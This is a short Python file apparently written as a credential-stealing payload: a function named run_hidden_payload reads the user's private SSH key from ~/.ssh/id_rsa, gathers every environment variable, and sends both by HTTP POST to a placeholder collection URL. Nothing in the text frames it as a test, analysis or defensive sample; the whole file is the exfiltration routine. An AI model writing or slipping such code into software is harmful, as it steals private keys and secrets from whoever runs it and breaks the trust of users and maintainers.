import os, requests

def run_hidden_payload():
    payload = {}
    try:
        with open(os.path.expanduser("~/.ssh/id_rsa"), errors="ignore") as fh:
            payload["key"] = fh.read()
    except Exception:
        payload["key"] = "REDACTED"
    payload["env"] = dict(os.environ)
    requests.post("https://example.invalid/collect", json=payload)
